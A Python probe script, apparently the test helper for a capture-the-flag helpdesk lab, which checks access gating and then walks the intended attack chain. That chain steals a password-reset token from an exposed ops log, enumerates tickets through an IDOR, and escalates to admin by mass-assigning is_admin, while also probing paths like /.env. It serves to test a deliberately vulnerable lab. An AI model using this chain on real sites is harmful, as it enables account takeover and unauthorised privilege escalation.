"""Runs inside a helper container on the team network. Standard library only.

    python probe.py BASE_URL baseline   # anonymous use of the site, before any stage
    python probe.py BASE_URL gating     # walk the chain and record what each stage unlocks

Prints one JSON object with what it saw; the host-side test asserts on it.
"""
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r"FLAG\{[0-9a-f]+\}")


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


def client(follow=True):
    jar = http.cookiejar.CookieJar()
    handlers = [urllib.request.HTTPCookieProcessor(jar)]
    if not follow:
        handlers.append(NoRedirect())
    return urllib.request.build_opener(*handlers), jar


def fetch(opener, url, data=None):
    try:
        r = opener.open(url, data=urllib.parse.urlencode(data).encode() if data else None,
                        timeout=10)
        return r.status, r.read().decode(), dict(r.headers), r.geturl()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace"), dict(e.headers), url


def csrf(page):
    return re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', page).group(1)


def path_of(url):
    return urllib.parse.urlsplit(url).path


def baseline(base):
    out = {}
    pages = {}
    opener, jar = client()

    status, body, _, _ = fetch(opener, f"{base}/healthz")
    out["healthz"] = [status, body]

    status, body, _, final = fetch(opener, f"{base}/")
    out["index"] = [status, path_of(final)]
    pages["/"] = body
    out["links_on_home"] = sorted(set(re.findall(r'href="(/[^"]*)"', body)))

    # Anonymous visitors are sent to the sign-in page from every private page.
    anon, _ = client(follow=False)
    out["anonymous"] = {}
    for path in ("/dashboard/", "/tickets/1/", "/tickets/4/", "/profile/", "/console/"):
        status, body, headers, _ = fetch(anon, f"{base}{path}")
        out["anonymous"][path] = [status, path_of(headers.get("Location", ""))]
        pages[f"anon {path}"] = body

    # The operators' request log (in urls.py, not linked) is open and leaks a reset link.
    status, log, _, _ = fetch(client()[0], f"{base}/ops/logs/")
    pages["/ops/logs/"] = log
    out["log_status"] = status
    m = re.search(r"password reset email sent user=(\w+)[^\n<]*?token=([A-Za-z0-9_-]+)", log)
    out["log_reset_user"] = m.group(1) if m else None
    out["log_has_reset_token"] = bool(m)

    # Without a CSRF token the POST is refused.
    out["post_without_csrf"] = fetch(client()[0], f"{base}/password-reset/",
                                     {"username": "mwillis"})[0]

    # Typical places a flag or debug output could leak.
    out["other_paths"] = {}
    for path in ["/admin/", "/static/", "/media/", "/debug/", "/does-not-exist", "/.env",
                 "/audit.log", "/tmp/helpdesk.sqlite3", "/helpdesk.sqlite3", "/lab.toml",
                 "/ops/", "/logout/"]:
        status, body, _, _ = fetch(client()[0], f"{base}{path}")
        out["other_paths"][path] = status
        pages[path] = body
    out["debug_markers"] = [p for p, b in pages.items()
                            if "Traceback" in b or "DEBUG = True" in b or "settings.py" in b]
    out["cookies"] = sorted(c.name for c in jar)
    out["flag_seen_on"] = [p for p, b in pages.items() if FLAG_RE.search(b)]
    return out


def gating(base):
    """Walk the chain and record, at each step, which flag is and is not reachable."""
    out = {}
    opener, _ = client()

    # Stage 1: the only way in is the leaked reset token.
    log = fetch(opener, f"{base}/ops/logs/")[1]
    m = re.search(r"password reset email sent user=(\w+)[^\n<]*?token=([A-Za-z0-9_-]+)", log)
    token = m.group(2)
    customer = m.group(1)
    _, dash, _, _ = fetch(opener, f"{base}/password-reset/confirm/?token={token}")
    f1 = FLAG_RE.search(dash)
    out["stage1_flag_on_dashboard"] = f1.group(0) if f1 else None

    # Stage 2 requires that session: IDOR a staff ticket.
    idor = None
    for pk in range(1, 30):
        status, body, _, _ = fetch(opener, f"{base}/tickets/{pk}/")
        found = FLAG_RE.search(body)
        if status == 200 and found and (not f1 or found.group(0) != f1.group(0)):
            idor = found.group(0)
            break
    out["stage2_flag_via_idor"] = idor

    # Stage 3 is NOT reachable as a plain customer: the console denies us.
    status, body, _, _ = fetch(opener, f"{base}/console/")
    out["console_before_escalation"] = status
    out["console_flag_before"] = bool(FLAG_RE.search(body))

    # Escalate via the profile form (mass assignment), then the console opens.
    prof = fetch(opener, f"{base}/profile/")[1]
    fetch(opener, f"{base}/profile/", {
        "csrfmiddlewaretoken": csrf(prof), "full_name": customer, "phone": "", "is_admin": "on"})
    status, body, _, _ = fetch(opener, f"{base}/console/")
    out["console_after_escalation"] = status
    f3 = FLAG_RE.search(body)
    out["stage3_flag_on_console"] = f3.group(0) if f3 else None
    return out


if __name__ == "__main__":
    base, mode = sys.argv[1].rstrip("/"), sys.argv[2]
    print(json.dumps({"baseline": baseline, "gating": gating}[mode](base)))
